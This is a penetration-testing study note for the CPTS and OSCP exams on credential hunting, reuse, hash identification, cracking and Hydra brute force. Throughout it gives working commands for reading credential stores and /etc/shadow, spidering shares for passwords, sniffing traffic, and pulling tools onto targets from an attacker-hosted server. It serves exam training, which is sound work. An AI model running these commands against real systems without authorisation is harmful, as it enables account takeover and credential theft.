---
aliases:
  - credentials
  - 07-CREDENTIALS
---
---

aliases:

- credentials
- 07-CREDENTIALS

---

# 07 — Credentials

Credentials are the thread that ties a whole engagement together: a password found on one box unlocks the next box, the database, or root. This note covers the full loop:

1. **Hunt** — where credentials hide on a compromised host
2. **Reuse** — try what you find everywhere
3. **Identify** — work out what kind of hash you have
4. **Crack** — hashcat / John
5. **Brute force** — online guessing with Hydra

Related: [[ssh]] (using found keys) · [[0.7 cred_harvesting]] (Windows/AD stores: LSASS, SAM, NTDS, DPAPI) · [[hashcat]] · [[john]] · [[hydra]]

> **Contents** [[#1. Hunting for Credentials on a Host|§1 Hunt]] · [[#Network shares (SMB)|§1 Shares]] · [[#Network traffic (pcap files / sniffing)|§1 Network traffic]] · [[#2. Password Reuse — Try It Everywhere|§2 Reuse]] · [[#3. Identifying the Hash|§3 Identify]] · [[#4. Cracking|§4 Crack]] · [[#5. Online Brute Force — Hydra|§5 Brute force]] · [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

---

## 1. Hunting for Credentials on a Host

The most common places are **config files**, **logs**, and **history files**. linPEAS/winPEAS search many of these for you — their output often hands you a password directly:

```
[+] Searching passwords in config PHP files
/var/www/html/config.php: $conn = new mysqli(localhost, 'db_user', 'password123');
```

That one line gives you a database login **and** a password to try against every system user.

### Linux

Full checklist (configs, scripts, logs, Firefox decrypt, pcaps) → [[linux]] §3.7. Quick version:

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# History files — passwords typed as command arguments
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
cat ~/.zsh_history ~/.mysql_history ~/.python_history 2>/dev/null

# Environment — tokens and DB creds
env | grep -iE "pass|key|secret|token|api"

# Web app configs — extremely high value
cat /var/www/html/config.php /var/www/html/wp-config.php /var/www/html/.env 2>/dev/null
grep -rliE "password|passwd|db_pass" /var/www /opt /etc 2>/dev/null

# General configs / backups
find / \( -name "*.conf" -o -name "*.config" -o -name ".env" -o -name "*.bak" \) 2>/dev/null \
  | xargs grep -ilE "password|passwd|secret" 2>/dev/null

# Logs (readable if you're in the adm group)
grep -riE "pass|pwd" /var/log 2>/dev/null | head -50

# SSH keys — and where this host connects / who it trusts
find / \( -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" \) 2>/dev/null
grep -rlE '^-{5}BEGIN [A-Z0-9 ]*PRIVATE KEY-{5}$' /home /root /opt /var /etc /tmp 2>/dev/null   # keys under ANY name
ls -la /home/*/.ssh/ /root/.ssh/ 2>/dev/null
cat ~/.ssh/known_hosts ~/.ssh/config 2>/dev/null

# Stored creds people forget
cat ~/.netrc ~/.git-credentials 2>/dev/null
find / -name ".git" -type d 2>/dev/null      # then: git log -p | grep -iE 'pass|secret|key'

# Vaults → crack offline (section 4)
find / \( -name "*.kdbx" -o -name "*.psafe3" \) 2>/dev/null

# Mail spools
cat /var/mail/* /var/spool/mail/* 2>/dev/null

# Cloud creds
cat ~/.aws/credentials 2>/dev/null; ls -la ~/.azure ~/.config/gcloud 2>/dev/null

# Databases — users/notes tables often hold the next credential
mysql -u <user> -p'<pass>' -e "show databases;"
mysql -u <user> -p'<pass>' <db> -e "select * from users;"
find / \( -name "*.db" -o -name "*.sqlite" \) 2>/dev/null   # sqlite3 file.db ".tables"

# Password hashes (root-only normally)
cat /etc/shadow 2>/dev/null
```

### Windows

The full Windows list (unattend files, registry, PSReadLine, web.config, PuTTY, AutoLogon, SAM backups) lives in [[windows]] → _Filesystem & Credentials_. The top five:

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul
cmdkey /list
type C:\Windows\Panther\Unattend.xml 2>nul
reg query HKLM /f password /t REG_SZ /s 2>nul
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul
```

Memory and system stores (LSASS, SAM, LSA secrets, DPAPI, NTDS) → [[0.7 cred_harvesting]]. Stored app/browser passwords in one run → [[lazagne]].

### Network shares (SMB)

**When this applies:** you have **any** domain credentials (even a low-privilege user). Shares are often readable by every domain user and full of scripts, configs and "passwords.xlsx". Listing the shares themselves → [[enumeration]] SMB · [[netexec]] §4.

**Be strategic:** searching every file on every share takes a long time. Start with the shares most likely to hold credentials:

|Search first|Then|Skip until last|
|---|---|---|
|`IT`, `Admin`, `Scripts`, `Dev`, `Backup`, `SYSVOL`, `NETLOGON`, user home shares|`Finance`, `HR`, `Company`|`Photos`, `Marketing`, media folders|

**What to search for:**

|Type|Examples|
|---|---|
|Content keywords|`passw` (catches password/passwort/passwd), `user`, `cred`, `token`, `key`, `secret`, **the domain name** (`INLANEFREIGHT\` → finds `DOMAIN\user` + password lines)|
|File extensions|`.ini` `.cfg` `.conf` `.env` `.config` `.xml` `.ps1` `.bat` `.vbs` `.xlsx` `.docx` `.kdbx`|
|File names|`config`, `user`, `passw`, `cred`, `initial`, `onboarding`, `unattend`|

> **Localise keywords** for non-English targets: German `Benutzer` / `Passwort` / `Kennwort`, French `utilisateur` / `mot de passe`, Dutch `gebruiker` / `wachtwoord`.

#### From Kali (no domain-joined box needed)

**NetExec — one share at a time:**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# list shares + your access (READ / WRITE)
nxc smb <dc-ip> -u <user> -p '<pass>' --shares
# search file CONTENTS in one share (without --content it only matches file NAMES)
nxc smb <dc-ip> -u <user> -p '<pass>' --spider IT --content --pattern passw
# search file NAMES by regex, e.g. config/credential files
nxc smb <dc-ip> -u <user> -p '<pass>' --spider IT --regex '(passw|cred|config|\.kdbx$)'
# index every readable file on every share → JSON in ~/.nxc/modules/nxc_spider_plus/
nxc smb <dc-ip> -u <user> -p '<pass>' -M spider_plus
```

**MANSPIDER — searches every share and downloads what it finds** (also reads `.docx`/`.xlsx`/`.pdf` contents):

_Install (once, on Kali / Pwnbox):_

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Option A (recommended): Docker — nothing to install but the image
sudo docker pull blacklanternsecurity/manspider
sudo docker run --rm blacklanternsecurity/manspider --help
# Option B: native install with pipx (can take a while)
pip install pipx
pipx install git+https://github.com/blacklanternsecurity/MANSPIDER
# optional: text from images (OCR) and old .doc files
sudo apt install tesseract-ocr antiword
manspider --help
```

> Docker says `failed to connect to the docker API … docker.sock: no such file or directory`? The Docker service isn't running (normal on a fresh Pwnbox): `sudo systemctl start docker` (or `sudo service docker start`), then retry. Docker says `permission denied … docker.sock`? Put `sudo` in front of `docker`. pipx install gives `manspider: command not found`? Run `pipx ensurepath` and open a new terminal. With the native install, run `manspider <ip> …` instead of the long `docker run …` prefix. Loot then goes to `~/.manspider/loot` (add `-n` to not download).

_Run — blind workflow (exam: you don't know what's there):_

**0. Set variables once and make a short alias.** You type these values in every command.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# domain name: from `nxc smb <dc-ip>` → (domain:inlanefreight.local)
export DC=<dc-ip> D=inlanefreight.local U='<user>' P='<pass>'
# "manspider" = the long docker command (native install? skip this line)
alias manspider='sudo docker run --rm -v ./manspider:/root/.manspider blacklanternsecurity/manspider'
# which shares can you read? Spider those, skip the rest
nxc smb $DC -u "$U" -p "$P" --shares
```

**1–4. Four passes, broad → narrow.** If you use more than one filter in a single command (`-f`, `-e`, `-c`), a file has to match **all** of them. Keep the passes separate.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 1. FILE NAMES only (fast, reads no contents) — finds "passwords.xlsx", "creds.txt", unattend.xml
manspider $DC -d $D -u "$U" -p "$P" -f passw cred secret login account unattend backup vpn

# 2. SCRIPTS + CONFIGS whose CONTENT has a password (the usual winner)
manspider $DC -d $D -u "$U" -p "$P" -e ps1 bat cmd vbs config ini cfg conf xml env txt -c passw pwd cred secret

# 3. OFFICE / PDF documents with a password inside (slower: parses each document)
manspider $DC -d $D -u "$U" -p "$P" -e docx xlsx doc xls pdf -c passw

# 4. KEYS + VAULTS — every one is worth having, whatever it contains
manspider $DC -d $D -u "$U" -p "$P" -e kdbx ppk pem key pfx p12 -f id_rsa id_ed25519
```

**Tuning:**

|Need|Add|
|---|---|
|One share only (big network, or one share looks promising)|`--sharenames IT Scripts`|
|Skip junk shares|`--exclude-sharenames IPC$ print$ ADMIN$`|
|Search every host, not just the DC|Replace `$DC` with the subnet, e.g. `10.129.234.0/24`|
|You only have an NT hash|`-H <nthash>` instead of `-p`|
|Bigger files (default skips > 10 MB)|`-s 50M`|
|List matches without downloading|`-n`|
|Domain's own name as a keyword (`DOMAIN\user` lines)|`-c 'INLANEFREIGHT\\'` in pass 2|

**5. Read the loot — grep it all at once:**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ls -la manspider/loot/
# matching lines from text files, file name in front
grep -riE 'passw|pwd|cred|secret' manspider/loot/ 2>/dev/null
# Office/PDF files: open them by hand, or pull the text out of a .docx/.xlsx
unzip -p 'manspider/loot/<file>.docx' word/document.xml | sed 's/<[^>]*>/ /g' | grep -iE 'passw|user'
```

> Nothing found? Try different keywords in pass 2: `-c pass user login key token` (also `Passwort Kennwort` for German targets). Also make sure `--shares` showed READ on the shares you expected.

> You can give a whole subnet (`10.129.234.0/24`) instead of one IP to search every host's shares.

#### From a domain-joined Windows box

**PowerShell — quick first look at one share:**

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
# list a server's shares
net view \\DC01 /all
# file names + matching lines in one share
Get-ChildItem \\DC01\IT -Recurse -Include *.ini,*.cfg,*.config,*.ps1,*.bat,*.txt,*.xml -ErrorAction SilentlyContinue | Select-String -Pattern "passw|cred|secret"
```

**Snaffler — finds every readable share in the domain and searches it for you:**

_Get it (on Kali), then serve it to the box:_

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# precompiled .exe from the GitHub releases page (github.com/SnaffCon/Snaffler/releases)
mkdir -p ~/tools/snaffler && cd ~/tools/snaffler
wget https://github.com/SnaffCon/Snaffler/releases/latest/download/Snaffler.exe
# 404? open the releases page and download the .exe by hand
python3 -m http.server 8000
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
cd C:\Users\Public
iwr http://<tun0-ip>:8000/Snaffler.exe -OutFile Snaffler.exe
```

_Run:_

```cmd
:: ── TARGET MACHINE (cmd) — run as a domain user ──────────────
:: -s = print results to the screen · -o = also save to a file
Snaffler.exe -s -o snaffler.log
:: only these hosts (skips domain-wide discovery)
Snaffler.exe -s -n DC01,FS01
:: only this share / folder
Snaffler.exe -s -i \\DC01\IT
:: also search files for every AD username
Snaffler.exe -s -u
```

Other ways to get the `.exe` onto the box → [[file_transfers]].

|Snaffler output|Means|
|---|---|
|`[Share] {Green}<\\DC01\IT>(R)`|Share you can **read** → it gets searched|
|`[File] {Black}…` / `{Red}…`|Most interesting (passwords in code, keys, `unattend.xml`) → open first|
|`[File] {Yellow}…` / `{Green}…`|Maybe interesting (images, backups, big files) → check later|
|`(\\DC01\C$\Windows\Panther\unattend.xml)` + text after it|Full path, then the matching snippet|

> Lots of false positives. Open the **Red/Black** files first and check each one by hand.

**PowerHuntShares** (CPTS: nice to have) — writes an **HTML report** of every share, its permissions and interesting files. It can take hours on big networks.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# the module is one file: PowerHuntShares.psm1
git clone https://github.com/NetSPI/PowerHuntShares ~/tools/PowerHuntShares
cd ~/tools/PowerHuntShares
python3 -m http.server 8000
```

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
mkdir C:\Users\Public\PowerHuntShares; cd C:\Users\Public\PowerHuntShares
iwr http://<tun0-ip>:8000/PowerHuntShares.psm1 -OutFile PowerHuntShares.psm1
# "running scripts is disabled"? allow it for this window only
Set-ExecutionPolicy -Scope Process Bypass -Force
Import-Module .\PowerHuntShares.psm1
Invoke-HuntSMBShares -Threads 100 -OutputDirectory C:\Users\Public
# open the .html report in C:\Users\Public\SmbShareHunt-<date>\
```

Every hit goes in the creds table → spray it (§2). A `.kdbx` → [[john]] (`keepass2john`). An `unattend.xml` → [[windows]] _Filesystem & Credentials_.

### Network traffic (pcap files / sniffing)

**When this applies:** you find a capture file (`.pcap`, `.pcapng`, `.cap`) on a share or host, **or** you're root on a box and can sniff its traffic. Only **plaintext** protocols leak passwords. TLS traffic (HTTPS, LDAPS, SSH…) doesn't.

|Plaintext protocol (port)|What leaks|
|---|---|
|HTTP (80, 8080)|Login form POSTs, `Authorization: Basic` headers (base64 = `user:pass`), NTLM hashes|
|FTP (21) · Telnet (23)|`USER` / `PASS` in cleartext|
|POP3 (110) · IMAP (143) · SMTP (25)|Mail logins|
|SNMP v1/v2c (161/udp)|Community string (= the password) → try it with `snmpwalk`|
|LDAP (389) simple bind|Username + password in cleartext|
|SMB · LDAP · MSSQL · HTTP (NTLM)|NetNTLMv2 hashes → crack (`-m 5600`), **can't pass**|
|Kerberos (88)|AS-REQ pre-auth hashes (`-m 7500`) → crack|

**1. Find capture files on a host:**

```bash
# ── TARGET MACHINE (Linux) ────────────────────────────────────
find / \( -name "*.pcap" -o -name "*.pcapng" -o -name "*.cap" \) 2>/dev/null
```

```powershell
# ── TARGET MACHINE (Windows) ──────────────────────────────────
Get-ChildItem C:\ -Recurse -Include *.pcap,*.pcapng,*.cap -ErrorAction SilentlyContinue
```

→ copy it to your box ([[file_transfers]]).

**2. Or capture yourself (root needed, passive — not spoofing). More filters → [[tcpdump]]:**

```bash
# ── TARGET MACHINE (root) ─────────────────────────────────────
# list interfaces
ip -br a
# capture plaintext-auth ports for a few minutes, then Ctrl+C
tcpdump -i eth0 -w /tmp/cap.pcap port 21 or port 23 or port 80 or port 110 or port 143 or port 161 or port 389
```

**3. Pcredz — extracts everything in one pass (do this first):**

_Install (once):_

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
git clone https://github.com/lgandx/PCredz ~/tools/PCredz
cd ~/tools/PCredz
# dependencies (Debian/Kali/Pwnbox)
sudo apt install python3-pip libpcap-dev
pip3 install Cython
pip3 install python-libpcap
python3 ./Pcredz --help
```

> `pip3` says `externally-managed-environment`? Add `--break-system-packages`. A build error about `Python.h`? `sudo apt install python3-dev`, then retry. Still broken → Docker: in the PCredz folder, `sudo docker build . -t pcredz` then `sudo docker run --net=host -v $(pwd):/opt/Pcredz -it pcredz`.

_Run:_

```bash
# ── ATTACKER MACHINE — from ~/tools/PCredz ────────────────────
# -f = pcap file · -d = folder of pcaps · -i = live interface (root) · -t = timestamps · -v = verbose
python3 ./Pcredz -f demo.pcapng -t -v
#   Found SNMPv2 Community string: s3cr…
#   FTP User: le…   FTP Pass: qw…
```

Pcredz finds FTP, POP/IMAP/SMTP, SNMP strings, HTTP Basic/forms, NTLMv1/v2 and Kerberos hashes. It doesn't find everything, so check in Wireshark too.

**4. Wireshark — check by hand.** Type a filter in the top bar and press Enter:

|Filter|Shows|
|---|---|
|`http.request.method == "POST"`|Form submits (logins). Click one → look under _HTML Form URL Encoded_|
|`http contains "passw"` · `frame contains "pass"`|Any packet with the string in it (`frame` = all protocols)|
|`http.authorization`|Basic/NTLM auth headers|
|`ftp` · `pop` · `imap` · `smtp` · `snmp`|That protocol only|
|`ntlmssp`|NTLM logins (hashes)|
|`ip.addr == 10.10.10.5`|One host|
|`tcp.stream eq 53`|One whole conversation|

> **Follow TCP Stream:** right-click a packet → _Follow → TCP Stream_. This shows the whole conversation as text, e.g. a full FTP or Telnet login. **File → Export Objects → HTTP** saves the files sent over HTTP.

**No GUI?** Quick and rough:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
strings cap.pcap | grep -iE 'pass|user|login|auth'
```

---

## 2. Password Reuse — Try It Everywhere

People reuse passwords constantly — the DB password is frequently also a system user's, or root's.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
su -                          # root (needs a TTY — stabilise first)
su <user>                     # each real user from /etc/passwd
sudo -l                       # as the sudo password

# ── ATTACKER MACHINE ──────────────────────────────────────────
ssh <user>@TARGET_IP
nxc smb <subnet>/24 -u <user> -p '<pass>'           # Windows / domain — where else does it work?
nxc winrm <target> -u <user> -p '<pass>'
```

> **App-admin ≠ system-root.** A database or web-app account called `admin` means nothing at OS level — but its _password_ might.

---

## 3. Identifying the Hash

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hashcat --identify hash.txt         # suggests mode numbers
nth --text '<hash>'                 # name-that-hash — alternative identifier
```

### `/etc/shadow` prefixes

|Prefix|Algorithm|hashcat `-m`|John `--format`|
|---|---|---|---|
|`$1$`|md5crypt|500|`md5crypt`|
|`$2a$` / `$2b$` / `$2y$`|bcrypt|3200|`bcrypt`|
|`$5$`|sha256crypt|7400|`sha256crypt`|
|`$6$`|sha512crypt|1800|`sha512crypt`|
|`$y$`|yescrypt|❌ not supported|`crypt` (uses the system's libcrypt)|
|`$sha1$`|sha1crypt (old BSD)|15100|`sha1crypt`|
|`$gy$` / `$7$`|gost-yescrypt / scrypt|❌|`crypt`|

> **Modern Debian/Ubuntu/Kali use yescrypt (`$y$`).** hashcat can't crack it — use `john --format=crypt`.

### Windows / AD hashes — the three "hash" types (don't mix them up)

|Type|Where it comes from|Crack|Pass-the-hash?|
|---|---|---|---|
|**NT hash**|SAM, LSASS, NTDS (stored)|`-m 1000`|✅ yes|
|**NetNTLMv2**|Captured on the network (Responder, coercion)|`-m 5600`|❌ crack only|
|**DCC2 / MSCacheV2**|Cached domain logons (`$DCC2$`)|`-m 2100`|❌ crack only|

Kerberos: Kerberoast `-m 13100` · AS-REP roast `-m 18200`.

### Salted vs unsalted

- **Salted** (shadow, bcrypt, DCC2) — each hash must be cracked individually; lookup tables don't help.
- **Unsalted** (raw MD5/SHA1/SHA256, NT) — try online lookup first.

|Site|Notes|
|---|---|
|[crackstation.net](https://crackstation.net/)|MD5, SHA-1, SHA-256, NTLM, LM|
|[hashes.com](https://hashes.com/)|Large database, many algorithms|

> **Never paste client hashes into public sites on a real engagement** — that's leaking client data. Fine for labs.

---

## 4. Cracking

### Hashcat

GPU-accelerated — the fast option for most raw hashes. Full mode table → [[hashcat]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hashcat -m <mode> -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# with rules (capitalise, append digits, leetspeak…)
hashcat -m 1800 -a 0 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# show what's already cracked
hashcat -m 1800 hash.txt --show
```

### John the Ripper

Better for formats that need preprocessing (shadow files, archives, SSH keys, KeePass) and for yescrypt. Full reference → [[john]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --format=raw-md5 --wordlist=rockyou.txt hash.txt
john --single --format=raw-md5 hash.txt        # mutates usernames — needs "user:hash" lines
john --show hash.txt
```

#### /etc/shadow

John needs `/etc/passwd` and `/etc/shadow` merged:

```bash
# ── ATTACKER MACHINE — after copying both files back ──────────
unshadow passwd shadow > combined.txt
john --wordlist=/usr/share/wordlists/rockyou.txt combined.txt
#   yescrypt ($y$)?  add --format=crypt
```

#### Archives, keys and vaults — the `*2john` helpers

Each helper converts a file into a crackable hash line:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
zip2john archive.zip     > zip.hash
rar2john archive.rar     > rar.hash
ssh2john id_rsa          > ssh.hash         # passphrase-protected SSH key
keepass2john vault.kdbx  > kp.hash
john --wordlist=rockyou.txt <file>.hash
```

> **Is my SSH key encrypted?** `ssh-keygen -yf id_rsa`: prints a public key = no passphrase · asks "Enter passphrase" = encrypted → `ssh2john`. Using keys → [[ssh]]. **Office / PDF / 7z / OpenSSL-encrypted / BitLocker `.vhd`** → [[john]] (Password-protected files). Check the real type first with `file <name>`.

---

## 5. Online Brute Force — Hydra

Guessing passwords against a live service. **Default credentials first** (`creds search <product>`, 2–3 tries) → [[hydra#Default Credentials & Credential Stuffing|default creds]]. **Slow, noisy, and can lock accounts** — check the lockout policy first on Windows/AD ([[0.2 breaching]]), and prefer spraying a few likely passwords over a full wordlist. Full syntax → [[hydra]].

> **Only have names?** Generate usernames for `users.txt` → [[0.2 breaching#Generate the list with username-anarchy|username-anarchy]]

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hydra -l <user> -P rockyou.txt ssh://<target> -t 4      # -t 4: SSH dislikes many parallel tasks
hydra -l <user> -P rockyou.txt ftp://<target>
hydra -L users.txt -P passwords.txt ssh://<target>

# RDP — keep it gentle, the server drops parallel logins
hydra -L users.txt -P passwords.txt -t 1 -W 3 rdp://<target>
# SMB — Hydra runs 1 task anyway
hydra -L users.txt -P passwords.txt smb://<target>

# HTTP POST login form — F= is the text shown on a FAILED login
hydra -l admin -P rockyou.txt <target> \
  http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials"
```

**Which tool per service:**

|Service|Tool|Why|
|---|---|---|
|SSH, FTP, HTTP forms, IMAP/POP3, RDP|`hydra`|Broad protocol support|
|SMB, WinRM, MSSQL, LDAP (Windows/AD)|`nxc <proto> T -u users.txt -p passwords.txt --continue-on-success`|Speaks modern SMB, shows `(Pwn3d!)`, handles `--local-auth` · Hydra has no WinRM module → [[netexec]]|

**Reading Hydra results:**

|You see|Meaning|Do|
|---|---|---|
|`[22][ssh] host: … login: user password: pass`|Valid login|Log in, then try it everywhere (§2)|
|`[rdp] account … might be valid but account not active for remote desktop`|**Password is right**, but the user may not RDP|Same creds on WinRM / SMB (`nxc`), and note it|
|`[ERROR] invalid reply from target smb://…`|Old Hydra can't speak SMBv3|Use `nxc smb` instead (Metasploit `smb_login` also works, but OSCP: one MSF machine)|
|`[WARNING] … reduce the tasks: use -t 4`|Too many parallel logins for the service|Add `-t 4` (SSH) / `-t 1 -W 3` (RDP)|

Found valid creds? Log in: SSH → [[ssh]] · WinRM → `evil-winrm -i <target> -u <user> -p '<pass>'` · RDP → `xfreerdp /v:<target> /u:<user> /p:'<pass>' /cert:ignore` · SMB → `smbclient //<target>/<share> -U <user>` (all in [[enumeration]]).

---

## Exam Tips (CPTS / OSCP)

- **Read configs before cracking anything** — a plaintext DB password is faster than any wordlist.
- **Every password gets tried everywhere** — `su`, SSH, `sudo -l`, SMB/WinRM across the subnet.
- **Know your three Windows hash types** — only NT hashes can be passed.
- **yescrypt (`$y$`) → John `--format=crypt`**, not hashcat.
- **Keep a running creds table** (user · secret · type · where found · where it works). It drives lateral movement and becomes a report appendix.
- **Got any domain user? Search the shares.** `nxc --spider … --content` or MANSPIDER from Kali, Snaffler from a domain-joined box. Start with IT/scripts shares. OSCP: fine (it's enumeration, not exploitation). CPTS: expect it.
- **A `.pcap` on a share or host = run Pcredz, then Wireshark `Follow TCP Stream`.** OSCP: rare, but it happens (FTP/SMB shares). CPTS: expect it. Sniffing as root with `tcpdump` is passive and allowed. Poisoning with Responder is not allowed on OSCP.
- **Hydra last, and gently** — lockouts can end your access (and on a real test, annoy the client).